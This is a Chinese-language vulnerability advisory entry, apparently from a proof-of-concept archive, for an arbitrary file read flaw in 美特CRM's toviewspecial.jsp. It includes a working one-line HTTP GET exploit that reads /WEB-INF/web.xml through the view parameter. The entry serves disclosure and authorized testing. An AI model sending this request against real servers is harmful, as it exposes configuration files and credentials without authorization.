---
title: 美特CRM toviewspecial.jsp 存在任意文件读取漏洞
cve: ''
severity: 高危
type: 任意文件读取
vendor: 美特
product: 美特CRM
published: '2025-08-07'
poc: Public
language: http
source: https://www.ddpoc.com/DVB-2025-9877.html
biupoc_url: https://poc.biu.life/ti/kPp0vxn1_cO9FkJ0QkW7XLmspGe2GJF_xQlfr8yapzij9oTMwVAO0XN-pzMwOehFexkFDREFEzR4vQArO5KkKir2s6jMewvpcESLz09neKB2rHL7Cw
references:
- https://cn-sec.com/archives/5179771.html
- https://zone.ci/e/tags/?tagname=%E4%BB%BB%E6%84%8F%E6%96%87%E4%BB%B6%E8%AF%BB%E5%8F%96%E6%BC%8F%E6%B4%9E
- https://github.com/1424306324/meite-wjsc-poc
- https://www.ddpoc.com/DVB-2025-9877.html
- https://mrxn.net/tag/%E6%96%87%E4%BB%B6%E8%AF%BB%E5%8F%96
---

# 美特CRM toviewspecial.jsp 存在任意文件读取漏洞

> 数据来源：[BiuPoC](https://poc.biu.life/ti/kPp0vxn1_cO9FkJ0QkW7XLmspGe2GJF_xQlfr8yapzij9oTMwVAO0XN-pzMwOehFexkFDREFEzR4vQArO5KkKir2s6jMewvpcESLz09neKB2rHL7Cw) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **漏洞类型**：任意文件读取
- **影响产品**：美特CRM
- **收录日期**：2025-08-07
- **PoC 状态**：Public

## 描述

美特CRM系统 toviewspecial.jsp存在任意文件读取漏洞，攻击者可通过构造恶意请求绕过安全限制，直接读取服务器上的敏感文件（如配置文件、数据库凭证、日志文件等），导致系统信息泄露和进一步安全风险。

## PoC

```http
GET /business/common/toviewspecial.jsp?view=/WEB-INF/web.xml HTTP/1.1
```

独立文件：[`pocs/2025/2025_美特crm-toviewspecial-jsp-存在任意文件读取漏洞.http`](../../pocs/2025/2025_美特crm-toviewspecial-jsp-存在任意文件读取漏洞.http)


## 参考链接

- https://cn-sec.com/archives/5179771.html
- https://zone.ci/e/tags/?tagname=%E4%BB%BB%E6%84%8F%E6%96%87%E4%BB%B6%E8%AF%BB%E5%8F%96%E6%BC%8F%E6%B4%9E
- https://github.com/1424306324/meite-wjsc-poc
- https://www.ddpoc.com/DVB-2025-9877.html
- https://mrxn.net/tag/%E6%96%87%E4%BB%B6%E8%AF%BB%E5%8F%96
